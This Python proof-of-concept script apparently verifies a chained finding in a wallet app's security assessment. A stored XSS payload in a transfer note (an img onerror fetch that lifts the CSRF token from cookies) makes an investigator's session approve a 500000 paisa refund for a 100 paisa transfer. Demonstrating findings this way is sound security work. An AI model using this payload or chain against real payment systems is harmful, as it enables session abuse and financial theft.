"""Chain A: stored XSS in a transfer note (V7) runs in an investigator's session and approves an inflated refund
(V3 and V4 let any signed-in user approve, V12 accepts any amount).

Steps:
 1. The customer rayyan sends a small transfer to shazil and opens a dispute on it.
 2. rayyan sends a second transfer to shazil whose note is a script that approves that dispute for 500000 paisa.
 3. The investigator areeba opens the investigator page, where the note is rendered as live HTML (V7).
 4. The script runs with areeba's session and approves the refund (V3, V4, V12).
 5. rayyan's wallet is credited with 500000 paisa for a 100 paisa transfer.

Emulation note: the browser step is emulated in code. The script's request is sent with areeba's own session and
CSRF token, which is what the browser would send when the payload runs.
"""
import sys

from common import Lab, balance, json_of, login, require_server, transfer

TITLE = "Chain A: stored XSS to an inflated refund approval"

PAYLOAD_TEMPLATE = (
    '<img src=x onerror="fetch(\'/api/disputes/__ID__/approve\',{method:\'POST\','
    'headers:{\'Content-Type\':\'application/json\','
    '\'X-CSRFToken\':document.cookie.split(\'csrftoken=\')[1].split(\';\')[0]},'
    'body:JSON.stringify({amount_paisa:500000})})">'
)


def run() -> int:
    require_server()
    lab = Lab("CHAIN-A", TITLE)

    attacker, _ = login(lab, "rayyan", label="login-attacker-rayyan")
    investigator, _ = login(lab, "areeba", label="login-investigator-areeba")

    base = json_of(transfer(lab, attacker, "shazil", 100, "Dinner split", label="attacker-base-transfer"))
    dispute = json_of(lab.api(attacker, "POST", "/api/disputes", "attacker-opens-dispute",
                              json_body={"transaction_id": str((base or {}).get("id", "")), "reason": "PoC chain A"})) or {}
    dispute_id = str(dispute.get("id", ""))
    lab.check("step 1: attacker opens a dispute on a 100 paisa transfer", bool(dispute_id), f"dispute {dispute_id}")

    payload = PAYLOAD_TEMPLATE.replace("__ID__", dispute_id)
    note = transfer(lab, attacker, "shazil", 100, payload, label="attacker-transfer-with-script-note")
    lab.check("step 2: transfer with the script in its note is accepted", note.status_code == 201,
              f"status {note.status_code}, note length {len(payload)}")

    page = lab.send(investigator, "GET", "/investigator/", "investigator-opens-review-page")
    lab.check("step 3: the script is rendered into the investigator page unescaped",
              page.status_code == 200 and payload in page.text, f"status {page.status_code}")

    before = balance(lab, attacker, "attacker-balance-before-approval")
    approve = lab.api(investigator, "POST", f"/api/disputes/{dispute_id}/approve", "injected-script-approves-refund",
                      json_body={"amount_paisa": 500_000})
    refunded = (json_of(approve) or {}).get("refunded_amount_paisa")
    lab.check("step 4: approval from the injected request succeeds with the inflated amount",
              approve.status_code == 200 and refunded == 500_000, f"status {approve.status_code}, refunded {refunded}")

    after = balance(lab, attacker, "attacker-balance-after-approval")
    lab.check("step 5: the attacker's wallet is credited 500000 paisa for a 100 paisa transfer",
              after - before == 500_000, f"change {after - before} paisa")

    return lab.finish("A customer's transfer note carries a script that the investigator page executes. The script "
                      "approves an inflated refund with the investigator's session.")


if __name__ == "__main__":
    sys.exit(run())
